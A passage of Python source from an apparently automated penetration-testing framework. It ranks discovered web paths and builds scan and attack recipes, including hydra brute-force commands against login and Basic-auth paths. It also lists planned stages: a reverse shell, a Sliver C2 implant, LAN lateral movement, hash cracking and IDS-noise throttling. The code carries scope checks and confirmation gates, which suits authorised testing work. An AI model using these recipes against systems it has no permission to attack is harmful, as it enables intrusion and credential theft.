        if _http_dead_budget_enabled() and binary in {
            "blazar-attack",
            "blazar-probe",
            "blazar-headers",
            "curl",
            "whatweb",
            "nuclei",
            "nikto",
            "gobuster",
            "feroxbuster",
            "sqlmap",
            "wpscan",
            "zaproxy",
            "zap.sh",
        }:
            return min(budget, _HTTP_UNREACHABLE_CMD_TIMEOUT)
        return budget
    return base


def auth_protected_paths(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> list[str]:
    """Paths tied to Basic/auth challenges or 401 content_paths (deduped)."""
    host = _session_approved_host(state, approved_targets)
    found: list[str] = []
    seen: set[str] = set()

    def add(raw: str) -> None:
        bare = _normalize_content_path(raw) or (raw or "").strip()
        if not bare.startswith("/") or is_foreign_content_path(bare, approved_host=host):
            return
        key = bare.lower()
        if key in seen:
            return
        seen.add(key)
        found.append(bare)

    for item in state.findings:
        tag = str(item.get("tag", "")).strip().lower()
        note = str(item.get("note", "")).strip()
        if tag not in {
            "basic_auth",
            "auth_required",
            "login_candidate",
            "auth_catchall",
        }:
            continue
        for match in re.finditer(
            r"(?i)(?:auth-protected path:|representative\s+|path\s+)\s*(/[^\s:,;\)\[]+)",
            note,
        ):
            add(match.group(1))
        for match in re.finditer(r"(?i)https?\s+path\s+(/[^\s:,;]+)", note):
            add(match.group(1))
    for entry in extract_session_paths(state, approved_host=host):
        if entry.get("status") == "401":
            add(entry["path"])
    return found


def extract_session_paths(
    state: SessionState,
    *,
    approved_host: str | None = None,
) -> list[dict[str, str]]:
    """Concrete paths from content_paths / nikto_hits findings (deduped)."""
    entries: list[dict[str, str]] = []
    seen: set[str] = set()
    host = approved_host or _session_approved_host(state)

    def add(path: str, *, status: str = "", source: str = "") -> None:
        bare = _normalize_content_path(path)
        if not bare or is_foreign_content_path(bare, approved_host=host):
            return
        key = bare.lower()
        if key in seen:
            return
        seen.add(key)
        entries.append(
            {
                "path": bare,
                "status": status or _path_status_from_note(path),
                "source": source,
            }
        )

    for item in state.findings:
        tag = str(item.get("tag", "")).strip().lower()
        note = str(item.get("note", "")).strip()
        source = str(item.get("source", "")).strip()
        if tag == "content_paths":
            # "discovered: /a (200), /b (301)" or "gobuster: no paths..."
            if "no paths" in note.lower():
                continue
            body = note
            if body.lower().startswith("discovered:"):
                body = body.split(":", 1)[1]
            for part in re.split(r"\s*,\s*", body):
                part = part.strip()
                if not part:
                    continue
                # Space-separated bare path lists: "/a /b /c" (not gobuster
                # "Status: 200 … /path" lines — those stay one token via normalize).
                if (
                    not re.search(r"(?i)\bStatus:\s*\d{3}\b", part)
                    and re.fullmatch(r"(?:/\S+)(?:\s+/\S+)+", part)
                ):
                    for token in part.split():
                        add(token, source=source or "content_paths")
                else:
                    add(part, source=source or "content_paths")
        elif tag == "nikto_hits":
            # Same hygiene as _parse_nikto_paths — never lift See:/http(s) refs.
            cut = _strip_nikto_reference_noise(note)
            for match in re.finditer(
                r"(?:\[\d{4,}\]|OSVDB-\d+)\s*:?\s*(/(?!/)[^\s:]+)",
                cut,
                re.IGNORECASE,
            ):
                add(match.group(1), source=source or "nikto_hits")
            for match in re.finditer(
                r"(?m)(?:^|[;\s])(/(?!/)[\w.%-][\w./%-]{0,99})",
                cut,
            ):
                add(match.group(1), source=source or "nikto_hits")
    return entries


def prioritize_content_paths(
    state: SessionState | None = None,
    *,
    paths: Sequence[str] | None = None,
    limit: int = 5,
    approved_targets: Iterable[str] | None = None,
) -> list[str]:
    """Top-N interesting paths for path_probe recipes (junk/foreign skipped)."""
    scored: list[tuple[int, str]] = []
    host = _session_approved_host(state, approved_targets)
    if paths is not None:
        for raw in paths:
            bare = _normalize_content_path(str(raw)) or str(raw).strip()
            if is_foreign_content_path(bare, approved_host=host):
                continue
            status = _path_status_from_note(str(raw))
            score = _path_interest_score(bare, status)
            if score < 0:
                continue
            scored.append((score, bare))
    elif state is not None:
        dead = dead_content_paths(state)
        for entry in extract_session_paths(state, approved_host=host):
            bare = entry["path"]
            if bare.lower() in dead:
                continue
            score = _path_interest_score(
                bare, entry.get("status", ""), source=entry.get("source", "")
            )
            if score < 0:
                continue
            scored.append((score, bare))
    scored.sort(key=lambda item: (-item[0], item[1]))
    out: list[str] = []
    seen: set[str] = set()
    for _, path in scored:
        key = path.lower()
        if key in seen:
            continue
        seen.add(key)
        out.append(path)
        if len(out) >= max(1, limit):
            break
    return out


def merge_content_paths(
    state: SessionState,
    *,
    paths: Sequence[str],
    source: str,
    approved_targets: Iterable[str] | None = None,
) -> None:
    """Union new paths into the structural content_paths finding."""
    host = _session_approved_host(state, approved_targets)
    cleaned: list[str] = []
    seen: set[str] = set()
    for entry in extract_session_paths(state, approved_host=host):
        bare = entry["path"]
        if is_foreign_content_path(bare, approved_host=host):
            continue
        status = entry.get("status", "")
        note = f"{bare} ({status})" if status else bare
        key = bare.lower()
        if key in seen:
            continue
        seen.add(key)
        cleaned.append(note)
    for raw in paths:
        bare = _normalize_content_path(str(raw)) or str(raw).strip()
        if not bare.startswith("/") or is_foreign_content_path(bare, approved_host=host):
            continue
        status = _path_status_from_note(str(raw))
        size = _path_size_from_note(str(raw))
        marker = ""
        if "[catchall" in str(raw).lower():
            m = re.search(r"\[catchall×\d+\]", str(raw), re.IGNORECASE)
            marker = f" {m.group(0)}" if m else " [catchall]"
        if status and size:
            note = f"{bare} ({status} size:{size}){marker}"
        elif status:
            note = f"{bare} ({status}){marker}"
        else:
            note = f"{bare}{marker}"
        key = bare.lower()
        if key in seen:
            continue
        seen.add(key)
        cleaned.append(note)
    if not cleaned:
        return
    # Second-pass collapse for notes that arrived without size (or pre-collapse).
    cleaned, clusters = collapse_uniform_response_paths(cleaned, min_cluster=3)
    # Preserve catch-all markers already stamped by _parse_gobuster_paths.
    for raw in paths:
        raw_s = str(raw)
        if "[catchall" not in raw_s.lower():
            continue
        bare = _normalize_content_path(raw_s) or raw_s.split()[0]
        status = _path_status_from_note(raw_s)
        size = _path_size_from_note(raw_s)
        m = re.search(r"\[catchall×(\d+)\]", raw_s, re.IGNORECASE)
        count = m.group(1) if m else "?"
        # Ensure representative note keeps the marker in content_paths.
        stamped = False
        for i, note in enumerate(cleaned):
            if (_normalize_content_path(note) or note).lower() == bare.lower():
                if "[catchall" not in note.lower():
                    cleaned[i] = f"{note} [catchall×{count}]"
                stamped = True
                break
        if not stamped and bare.startswith("/"):
            if status and size:
                cleaned.append(f"{bare} ({status} size:{size}) [catchall×{count}]")
            else:
                cleaned.append(f"{bare} [catchall×{count}]")
        # Synthesize cluster summary when parse already collapsed.
        if not any(c.get("representative", "").lower() == bare.lower() for c in clusters):
            clusters.append(
                {
                    "status": status or "?",
                    "size": size or "?",
                    "count": count,
                    "representative": bare,
                    "prefix": bare,
                    "examples": "(collapsed at parse; siblings omitted)",
                }
            )
    upsert_finding(
        state,
        tag="content_paths",
        source=source,
        note="discovered: " + ", ".join(cleaned[:40]),
    )
    for cluster in clusters:
        prefix = cluster.get("prefix") or cluster.get("representative") or "/?"
        upsert_finding(
            state,
            tag="auth_catchall",
            source=source,
            note=(
                f"identical HTTP {cluster.get('status')} size:{cluster.get('size')} "
                f"for {cluster.get('count')} wordlist hits "
                f"(likely shared auth realm / location catch-all — not distinct apps); "
                f"representative {cluster.get('representative')}"
                + (
                    f" (prefix ~{cluster.get('prefix')}*)"
                    if cluster.get("prefix")
                    and cluster.get("prefix") != cluster.get("representative")
                    else ""
                )
                + f"; also: {cluster.get('examples', '')}"
            )[:400],
        )
    sync_login_candidate_findings(state, approved_targets=approved_targets)


def path_probe_recipes(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 5,
) -> list[dict[str, str]]:
    """Build path→recipe follow-ups from content_paths (top N, junk skipped).

    Prefers gobuster (status-bearing) paths; nikto only contributes real on-host
    ``/path`` findings. Returns dicts with tool/command/gate/note/path. Gated
    nuclei always ``gate=confirm``. Allowlisted whatweb is ``gate=auto`` and may
    be auto-run after gobuster via ``auto_path_whatweb_commands`` (nuclei never
    auto-runs). Hydra is CONFIRM-only: when a login-like path is known
    (``login_candidate`` / ``login_form``), emit a recipe template — never auto-run.
    """
    host = primary_assessment_target(approved_targets)
    if not host:
        return []
    scheme, authority = assessment_http_authority(approved_targets, state)
    auth_host, auth_port = _authority_host_port(authority)
    sync_login_candidate_findings(state, approved_targets=approved_targets)
    top = prioritize_content_paths(
        state, limit=limit, approved_targets=approved_targets
    )
    if not top:
        return []
    tags = _finding_tags(state)
    already_cmds = {" ".join(cmd.split()) for cmd in state.executed_commands}
    recipes: list[dict[str, str]] = []

    def add(tool: str, command: str, gate: str, note: str, path: str) -> None:
        key = " ".join((command or "").split())
        if key and key in already_cmds:
            return
        if any(
            item.get("command") == command and item.get("tool") == tool for item in recipes
        ):
            return
        recipes.append(
            {
                "tool": tool,
                "command": command,
                "gate": gate,
                "note": note,
                "path": path,
            }
        )

    for path in top:
        if is_foreign_content_path(path, approved_host=host):
            continue
        if path_is_dead(state, path):
            continue
        # Skip speculative sibling logins when real login.php exists.
        login_paths = {
            p.lower()
            for p in prioritize_content_paths(state, limit=20, approved_targets=approved_targets)
            if path_looks_like_login(p)
        }
        if (
            path.lower() in {"/login", "/user/login", "/admin/login"}
            and "/login.php" in login_paths
        ):
            continue
        url = join_target_url(scheme, authority or host, path)
        # Allowlisted fingerprint (no curl): propose whatweb on the concrete URL.
        if tool_binary_available("whatweb"):
            add(
                "whatweb",
                f"whatweb --no-errors -a 1 {url}",
                "auto",
                f"Fingerprint discovered path {path} (allowlisted)",
                path,
            )
        if tool_binary_available("nuclei") and should_propose_path_nuclei(state):
            add(
                "nuclei",
                f"nuclei -u {url} -severity medium,high -silent",
                "stage2_auto",
                f"Targeted nuclei on {path} (Stage 2 auto after exploit approve)",
                path,
            )
        if path_looks_like_login(path) or path_triage_family(path) == "login":
            # Prefer Basic http-get when this path is a known 401/Basic realm.
            auth_paths = set(auth_protected_paths(state, approved_targets=approved_targets))
            if path in auth_paths and tags & {"basic_auth", "auth_required"}:
                pass  # Basic recipe added below; skip form template for this path
            elif "login_form" in tags or "login_candidate" in tags:
                if tool_binary_available("hydra"):
                    add(
                        "hydra",
                        build_hydra_http_post_form(
                            auth_host or host,
                            path,
                            port=auth_port,
                            state=state,
                        ),
                        "confirm",
                        (
                            f"Hydra http-post-form recipe for {path} "
                            "(CONFIRM only; never auto-run)"
                        ),
                        path,
                    )
                else:
                    add(
                        "hydra",
                        "",
                        "confirm",
                        f"Login-like path {path} noted; hydra binary missing on PATH",
                        path,
                    )
            else:
                add(
                    "hydra",
                    "",
                    "confirm",
                    (
                        f"Login-like path {path} — run content discovery / whatweb "
                        "before hydra http-form"
                    ),
                    path,
                )
    # Stage 2: Basic-auth hydra when a WWW-Authenticate / 401 path is known.
    if "basic_auth" in tags or "auth_required" in tags:
        auth_paths = auth_protected_paths(state, approved_targets=approved_targets)
        if auth_paths and tool_binary_available("hydra"):
            path = auth_paths[0]
            add(
                "hydra",
                build_hydra_http_basic(
                    auth_host or host,
                    path,
                    use_https=scheme == "https" or _prefer_https(state),
                    port=auth_port,
                    state=state,
                ),
                "confirm",
                (
                    f"Hydra Basic-auth (http-get) on {path} "
                    "(CONFIRM only; Stage 2 exploit)"
                ),
                path,
            )
    return recipes


def _exploit_path_recipes_impl(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 12,
) -> list[dict[str, str]]:
    """Stage 2 CONFIRM-only exploit recipes — see ``recipes_impl``."""
    from blazar_core.recipes_impl import _exploit_path_recipes_impl as _impl

    return _impl(state, approved_targets=approved_targets, limit=limit)

def _cf_fanout_allowed(state: SessionState, command: str) -> bool:
    """N51: False when CF pacing blocks XSS/WAF-sensitive ``command``."""
    try:
        from blazar_core.circuit_breaker import cf_pacing_blocks_command

        return not cf_pacing_blocks_command(command, state)
    except Exception:  # noqa: BLE001
        return True


def gated_recon_remain(state: SessionState) -> bool:
    """True while gated recon gaps (hist URL / content enum / TLS) are unfilled.

    Profile-independent core of ``pending_deep_recon_remain`` (N51 uses it so
    CF recon-continue ordering applies under cheap profiles too).
    """
    return bool(gated_recon_gaps(state))


def gated_recon_gaps(state: SessionState) -> list[str]:
    """Names of unfilled gated recon gaps (``historical_url`` / ``content_enum`` / ``tls``)."""
    tags = _finding_tags(state)
    executed_bins = {
        (command_binary(c) or "").lower()
        for c in (getattr(state, "executed_commands", None) or [])
    }
    gaps: list[str] = []
    # Historical URL harvest (N42) — pending until done tag or binary ran.
    hist_done = bool(
        tags
        & {
            "historical_url_done",
            "gau_done",
            "wayback_done",
            "waymore_done",
        }
    ) or bool(executed_bins & {"gau", "waybackurls", "waymore"})
    if not hist_done:
        gaps.append("historical_url")
    # Content enum — pending until discovery done or gobuster/ffuf ran.
    enum_done = bool(
        tags & {"content_discovery_done", "deep_enum_done"}
    ) or bool(executed_bins & {"gobuster", "feroxbuster", "ffuf"})
    if not enum_done:
        gaps.append("content_enum")
    # TLS review — pending until sslscan/testssl evidence.
    tls_done = bool(tags & {"tls_review"}) or bool(
        executed_bins & {"sslscan", "testssl.sh"}
    )
    if not tls_done:
        gaps.append("tls")
    return gaps


def pending_deep_recon_remain(state: SessionState) -> bool:
    """True under deep when gated recon (gau/gobuster/sslscan/…) still pending.

    N51: do not mark dig exhausted / auto-finish Stage-3 while these remain.
    """
    try:
        from blazar_core.session_rails import session_deep_dig

        if not session_deep_dig(
            state, resolve_attack_profile=resolve_attack_profile
        ) and resolve_recon_profile(state=state) != "deep":
            return False
    except Exception:  # noqa: BLE001
        from blazar_core.session_rails import session_deep_dig

        if not session_deep_dig(state):
            return False
    return gated_recon_remain(state)


def next_exploit_gated_command(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
) -> str | None:
    """Next Stage 2 exploit recipe — see ``propose_drain``."""
    from blazar_core.propose_drain import next_exploit_gated_command as _next
    return _next(state, approved_targets=approved_targets)

def format_campaign_coverage_section(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str:
    """Honest Proven / Attempted / Seeded-untested / Remit-blocked card block."""
    tags = _finding_tags(state)
    approved = list(approved_targets or ())
    lines = [
        "Campaign coverage (honest — no invented vulns):",
        "Proven:",
    ]
    proven_notes: list[str] = []
    for item in state.findings:
        if str(item.get("tag", "")).lower() != "access_proof":
            continue
        note = str(item.get("note", "")).strip()
        if note:
            proven_notes.append(note[:200])
    for route in state.routes:
        if str(route.get("status", "")).lower() != "proven":
            continue
        proven_notes.append(
            f"{route.get('vector')} {route.get('path')} via {route.get('tool')}"
        )
    if proven_notes:
        for note in proven_notes[:6]:
            lines.append(f"- {note}")
    else:
        lines.append("- (none yet)")

    lines.append("Attempted:")
    attempted: list[str] = []
    proven_vectors = {
        str(route.get("vector", "")).lower()
        for route in state.routes
        if str(route.get("status", "")).lower() == "proven"
    }
    for tag, label, vector in (
        ("sqlmap_negative", "sqlmap — no confirmed injection", "sqli"),
        ("sqlmap_inconclusive", "sqlmap — inconclusive / truncated", "sqli"),
        ("sqlmap_tested", "sqlmap hypothesis exercised", "sqli"),
        ("hydra_attempted", "hydra — no login", "form_auth"),
        ("xss_tested", "XSS-module path probed", "xss"),
        ("csrf_tested", "CSRF-module path probed", "csrf"),
        ("graphql_tested", "GraphQL endpoint probed", "graphql_probe"),
        ("ssrf_tested", "SSRF-candidate path probed", "ssrf"),
        ("nuclei_empty", "nuclei — no medium/high hits", "path_nuclei"),
    ):
        if tag not in tags:
            continue
        # Confirmed XSS/CSRF belong under Proven (routes), not Attempted.
        if tag == "xss_tested" and (
            "xss" in proven_vectors or "xss_confirmed" in tags
        ):
            continue
        if tag == "csrf_tested" and (
            "csrf" in proven_vectors or "csrf_confirmed" in tags
        ):
            continue
        if tag == "sqlmap_tested" and (
            "sqli" in proven_vectors or "sqli_confirmed" in tags or "sqlmap_negative" in tags
            or "sqlmap_inconclusive" in tags
        ):
            continue
        attempted.append(label)
    for route in state.routes:
        if str(route.get("status", "")).lower() == "attempted":
            attempted.append(
                f"{route.get('vector')} {route.get('path')} via {route.get('tool')}"
            )
    if attempted:
        for note in attempted[:8]:
            lines.append(f"- {note}")
    else:
        lines.append("- (none recorded)")

    lines.append("Seeded but not tested:")
    seeded_untouched = high_value_seeded_untested(state, approved_targets=approved)
    if seeded_untouched:
        for path in seeded_untouched[:8]:
            lines.append(f"- {path}")
    else:
        lines.append("- (all high-value seeds exercised or none seeded)")

    lines.append("Remit-blocked / deferred modules:")
    remit: list[str] = []
    if "redis_service" in tags or operator_redis_focus(approved):
        remit.append("Redis FLUSH/CONFIG/SHUTDOWN / redis-brute (KEYS dump is CONFIRM-gated R2)")
    if "standing_shell_fired" not in tags and "standing_access_proven" not in tags:
        if standing_listener_configured():
            remit.append(
                "Standing reverse shell ready — CONFIRM `blazar-attack standing` (R3)"
            )
        else:
            remit.append(
                "Standing reverse shell — set BLAZAR_LHOST/BLAZAR_LPORT + listener, "
                "then CONFIRM blazar-attack standing (R3)"
            )
    if foothold_proven(state) and has_lan_scope(approved):
        neighbors = in_scope_lan_neighbors(state, approved)
        if neighbors:
            remit.append(
                f"LAN lateral (R4) — in-SCOPE neighbors: {', '.join(neighbors[:6])} "
                "(`use lateral` / CONFIRM)"
            )
        elif "lan_hosts" not in tags:
            remit.append(
                "LAN lateral (R4) — SCOPE has private IP/CIDR; run arp-scan then "
                "neighbor nmap/hydra (`use lateral`)"
            )
    elif not has_lan_scope(approved):
        remit.append("LAN lateral (R4) — add private IP/CIDR to SCOPE to unlock")
    tags_fp = tags
    fp_profile = normalize_footprint_profile(
        getattr(state, "footprint_profile", None) or "normal"
    )
    if "footprint_quiet_applied" in tags_fp or fp_profile in {"quiet", "paranoid"}:
        remit.append(
            f"Footprint (R6) — profile={fp_profile} "
            f"({nmap_timing_flag(state)}); `use footprint` to re-assess"
        )
    elif "footprint_assessed" in tags_fp:
        noise = _finding_note(state, "footprint_noise") or "assessed"
        remit.append(
            f"Footprint (R6) — assessed ({noise}); "
            "`use footprint quiet` / CONFIRM to throttle subsequent scans"
        )
    else:
        remit.append(
            "Footprint (R6) — `use footprint` / `use ids` to assess noise; "
            "`use footprint quiet` (CONFIRM) throttles nmap timing"
        )
    if "hash_candidate" in tags:
        remit.append(
            "Hashcat offline — hash evidenced; `use hashcat` / CONFIRM "
            "(hydra still used for live auth)"
        )
    else:
        remit.append(
            "Hashcat offline — waits for hash evidence (dumps); hydra for live login/SSH"
        )
    if resolve_sliver_client() or resolve_sliver_server():
        if "sliver_session" in tags:
            remit.append(
                "Sliver C2 — session evidenced; `use sliver` / CONFIRM sessions"
            )
        elif "sliver_implant" in tags:
            remit.append(
                "Sliver C2 — implant ready; host + pull on target, then `use sliver`"
            )
        else:
            remit.append(
                "Sliver C2 — `use sliver` / CONFIRM daemon→mTLS→generate "
                "(replaces Metasploit; set BLAZAR_LHOST)"
            )
    else:
        remit.append("Sliver C2 — install sliver-client/server; set BLAZAR_LHOST")
    for item in remit:
        lines.append(f"- {item}")
    return "\n".join(lines)


def high_value_seeded_untested(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> list[str]:
    """Paths that look like XSS/CSRF/SQLi/login/GraphQL seeds but are not yet exercised.

    Used to keep full-campaign Stage 2 from emitting a card while high-value
    recipes remain seeded-untested (unless the walk budget is exhausted).
    """
    tags = _finding_tags(state)
    tested_cmds = {" ".join(c.split()) for c in state.executed_commands}
    approved = list(approved_targets or ())
    host = primary_assessment_target(approved) or ""
    seeded_untouched: list[str] = []
    for entry in extract_session_paths(state, approved_host=host):
        path = entry.get("path") or ""
        low = path.lower()
        if not any(
            tok in low
            for tok in (
                "vulnerabilit",
                "login",
                "graphql",
                "phpinfo",
                "xss",
                "csrf",
                "sqli",
                "console",
            )
        ):
            continue
        if any(path.lower() in c.lower() for c in tested_cmds):
            continue
        if "xss" in low and "xss_tested" in tags:
            continue
        if "csrf" in low and "csrf_tested" in tags:
            continue
        if "sqli" in low and (
            "sqlmap_tested" in tags
            or "sqlmap_done" in tags
            or "sqlmap_inconclusive" in tags
        ):
            continue
        if "graphql" in low and "graphql_tested" in tags:
            continue
        seeded_untouched.append(path)
    return seeded_untouched


def campaign_card_blocked_by_seeded(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
    steps_left: int = 0,
    full_campaign: bool = False,
) -> bool:
    """True when a full campaign must not emit the card yet (seeded XSS/CSRF/sqlmap left)."""
    if not full_campaign or steps_left <= 0:
        return False
    seeded = high_value_seeded_untested(state, approved_targets=approved_targets)
    if not seeded:
        return False
    # Only block when XSS/CSRF/SQLi-like seeds remain (not bare login/phpinfo alone).
    return any(
        tok in p.lower()
        for p in seeded
        for tok in ("xss", "csrf", "sqli", "vulnerabilit")
    )


def auto_path_whatweb_commands(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 3,
) -> list[str]:
    """Allowlisted whatweb argv for top triaged paths not yet executed.

    Intended for supervised auto-run after gobuster lands ``content_paths``.
    Never returns nuclei/hydra/gobuster. Empty when whatweb missing or no paths.
    N30/N35: path whatweb fanout only under ``BLAZAR_RECON_PROFILE=deep`` (fast
    keeps origin-level ``whatweb -a 1`` only). Deep default raises fanout cap.
    """
    if resolve_recon_profile(state=state) != "deep":
        return []
    if not tool_binary_available("whatweb"):
        return []
    # N35: deeper path fingerprint fanout under deep (still capped / tarpit-safe).
    effective_limit = max(limit, 6)
    cmds: list[str] = []
    for item in path_probe_recipes(
        state, approved_targets=approved_targets, limit=max(effective_limit, 1)
    ):
        if item.get("tool") != "whatweb":
            continue
        if str(item.get("gate", "")).lower() != "auto":
            continue
        cmd = str(item.get("command") or "").strip()
        if not cmd:
            continue
        cmds.append(cmd)
        if len(cmds) >= max(1, effective_limit):
            break
    return cmds


def remaining_recon_gaps(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> list[dict[str, str]]:
    """List evidence-backed recon gaps filled by Stage-1 allowlisted tools.

    N29: may include capped ``subfinder`` / ``amass`` / ``httpx`` when binaries
    exist and hostname SCOPE warrants (not unlimited ffuf/screenshot sprawl).
    Empty when Stage 1 already covered ports + fingerprints for observed listeners.
    """
    tags = _finding_tags(state)
    host = primary_assessment_target(approved_targets or ()) or ""
    gaps: list[dict[str, str]] = []

    def add(gid: str, note: str, tool: str, command: str, gate: str = "auto") -> None:
        if not command:
            return
        gaps.append(
            {
                "id": gid,
                "note": note,
                "tool": tool,
                "command": command,
                "gate": gate,
            }
        )

    if host and "open_ports" not in tags and "ports" not in tags:
        if tool_binary_available("nmap"):
            port_frag = nmap_port_argv_fragment(
                state,
                extra_focus=scope_focus_ports(approved_targets or ()),
                approved_targets=approved_targets,
            )
            add(
                "ports",
                "No open_ports yet — TCP port check",
                "nmap",
                f"nmap -sT -Pn {nmap_timing_flag(state)} {port_frag} {host}",
            )
    if host and "web_fingerprint" not in tags and "tech_stack" not in tags:
        if tool_binary_available("whatweb"):
            origin = primary_web_origin(approved_targets or ()) or f"http://{host}"
            add(
                "web_fingerprint",
                "No web fingerprint yet",
                "whatweb",
                f"whatweb --no-errors -a 1 {origin}",
            )
    if host and "tls_ports" in tags and "https_fingerprint" not in tags:
        if tool_binary_available("whatweb"):
            origin = primary_web_origin(approved_targets or ())
            https_url = origin if origin and origin.startswith("https://") else f"https://{host}"
            add(
                "https_fingerprint",
                "TLS ports open but HTTPS not fingerprinted",
                "whatweb",
                f"whatweb --no-errors -a 1 {https_url}",
            )
    if host and "http_alt_needs_https" in tags and "web_alt_8080_https" not in tags:
        # Only when :8080 is actually open — filtered alt ports must not spawn probes.
        if "8080" in observed_open_port_numbers(state) and tool_binary_available("whatweb"):
            add(
                "web_alt_8080_https",
                ":8080 needs HTTPS fingerprint (plain HTTP already known insufficient)",
                "whatweb",
                f"whatweb --no-errors -a 1 https://{host}:8080",
            )
    if (
        host
        and "tls_alt_ports" in tags
        and "https_alt_8443" not in tags
        and "https_alt_fingerprint" not in tags
    ):
        if tool_binary_available("whatweb"):
            add(
                "https_alt_8443",
                ":8443 open but not fingerprinted",
                "whatweb",
                f"whatweb --no-errors -a 1 https://{host}:8443",
            )
    # Light -sV only when ports known but service_versions missing (detects ssl/http on alt).
    if host and tags & {"open_ports", "ports"} and "service_versions" not in tags and "services" not in tags:
        if tool_binary_available("nmap"):
            port_frag = nmap_port_argv_fragment(
                state,
                extra_focus=scope_focus_ports(approved_targets or ()),
                approved_targets=approved_targets,
            )
            add(
                "service_versions",
                "Open ports without light -sV (needed to detect TLS-only alt listeners)",
                "nmap",
                f"nmap -sT -Pn {nmap_timing_flag(state)} -sV --version-light {port_frag} {host}",
            )
    # N29/N35: capped subdomain → httpx (allowlisted Stage-1 only; never ffuf here).
    # Under deep (N35 default), also emit amass when present + ensure surface dig.
    try:
        from blazar_core.parrot_tools import (
            build_amass_enum,
            build_httpx_probe,
            build_subfinder,
            is_hostname_scope_target,
            parse_subdomain_lines,
        )

        deep_recon = resolve_recon_profile(state=state) == "deep"
        if (
            host
            and is_hostname_scope_target(host)
            and "subdomain_list" not in tags
            and tool_binary_available("subfinder")
        ):
            add(
                "subdomain_enum",
                "Hostname SCOPE without subdomain_list — capped subfinder",
                "subfinder",
                build_subfinder(host),
                "auto",
            )
        if (
            deep_recon
            and host
            and is_hostname_scope_target(host)
            and "subdomain_list" not in tags
            and "amass_done" not in tags
            and tool_binary_available("amass")
        ):
            add(
                "amass_passive",
                "Deep recon — capped amass passive enum (hostname SCOPE; ≠Access)",
                "amass",
                build_amass_enum(host),
                "auto",
            )
        if (
            host
            and ("subdomain_list" in tags or "subdomain_candidate" in tags)
            and "httpx_live" not in tags
            and tool_binary_available("httpx")
        ):
            note = _finding_note(state, "subdomain_list") or ""
            hosts = parse_subdomain_lines(note)
            urls = [f"https://{h}" for h in hosts[:40]]
            if not urls:
                origin = primary_web_origin(approved_targets or ()) or f"https://{host}"
                urls = [origin]
            cmd = build_httpx_probe(urls=urls)
            if cmd:
                add(
                    "httpx_live",
                    "Subdomains known but httpx_live missing — capped live probe",
                    "httpx",
                    cmd,
                    "auto",
                )
        # N35 max recon: ensure Stage-1 blazar-surface runs under deep when headers known.
        origin = primary_web_origin(approved_targets or ()) or ""
        if (
            deep_recon
            and origin
            and "surface_dig_done" not in tags
            and tags & {"http_headers", "http_ready", "web_fingerprint"}
            and tool_binary_available("blazar-surface")
        ):
            add(
                "surface_dig",
                "Deep Stage-1 — capped blazar-surface JS/OpenAPI/GraphQL dig",
                "blazar-surface",
                f"blazar-surface {origin.rstrip('/')}",
                "auto",
            )
        # N43/N49: under deep Stage-1 gaps, soft-merge GHDB + stamp toolkit seeds
        # (live hist/GHDB/Censys probes stay CONFIRM via parrot_recon_recipes).
        if deep_recon and origin:
            try:
                from blazar_core.deep_toolkit_wire import ensure_deep_toolkit_wire

                ensure_deep_toolkit_wire(
                    state,
                    approved_targets=approved_targets,
                    soft_merge_ghdb=True,
                )
            except Exception:  # noqa: BLE001
                try:
                    from blazar_core.parrot_tools import ghdb_lite_paths

                    if "ghdb_candidate" not in tags and tags & {
                        "web_fingerprint",
                        "http_ready",
                        "http_headers",
                        "content_paths",
                    }:
                        merge_content_paths(
                            state,
                            paths=ghdb_lite_paths(limit=12),
                            source="n43_ghdb_deep_hint",
                        )
                except Exception:  # noqa: BLE001
                    pass
    except Exception:  # noqa: BLE001 — fail-open gaps
        pass
    return gaps


def selective_recon_followups(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 3,
) -> list[dict[str, str]]:
    """Allowlisted recon cmds for remaining gaps only (never gated exploit tools)."""
    already = {" ".join(cmd.split()) for cmd in state.executed_commands}
    out: list[dict[str, str]] = []
    for gap in remaining_recon_gaps(state, approved_targets=approved_targets):
        cmd = str(gap.get("command", "")).strip()
        key = " ".join(cmd.split())
        if not key or key in already:
            continue
        if any(item.get("command") == cmd for item in out):
            continue
        out.append(
            {
                "tool": str(gap.get("tool", "")),
                "command": cmd,
                "gate": str(gap.get("gate", "auto")),
                "note": f"Selective recon gap [{gap.get('id')}]: {gap.get('note', '')}",
                "path": "",
            }
        )
        if len(out) >= max(1, limit):
            break
    return out


def propose_next_actions(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 14,
) -> list[dict[str, str]]:
    """Short prioritized plan — see ``propose_drain``."""
    from blazar_core.propose_drain import propose_next_actions as _propose
    return _propose(state, approved_targets=approved_targets, limit=limit)

def next_path_probe_command(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
) -> str | None:
    """Next unused path_probe recipe command (CONFIRM required for gated tools)."""
    tags = _finding_tags(state)
    # After auth proof, do not burn the walk on low-value whatweb path spam —
    # prefer gated exploit/surface probes from the exploit walker instead.
    skip_whatweb = bool(
        tags
        & {
            "auth_proven",
            "auth_access_proof",
            "hydra_form_done",
            "admin_access_proven",
            "debug_console",
            "access_proof",
        }
    )
    for item in path_probe_recipes(state, approved_targets=approved_targets, limit=8):
        cmd = str(item.get("command") or "").strip()
        if not cmd:
            continue
        tool = str(item.get("tool", "")).strip().lower()
        gate = str(item.get("gate", "confirm")).strip().lower()
        if tool == "whatweb" and skip_whatweb:
            continue
        if tool == "nuclei" and not should_propose_path_nuclei(state):
            continue
        # Prefer gated nuclei first when proposing validation follow-ups.
        if gate in {"confirm", "stage2_auto"} or tool == "nuclei":
            return cmd
    for item in path_probe_recipes(state, approved_targets=approved_targets, limit=8):
        cmd = str(item.get("command") or "").strip()
        tool = str(item.get("tool", "")).strip().lower()
        if tool == "whatweb" and skip_whatweb:
            continue
        if tool == "nuclei" and not should_propose_path_nuclei(state):
            continue
        if cmd:
            return cmd
    return None


def format_next_actions_plan(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 6,
) -> str:
    """Operator-facing prioritized next-actions block."""
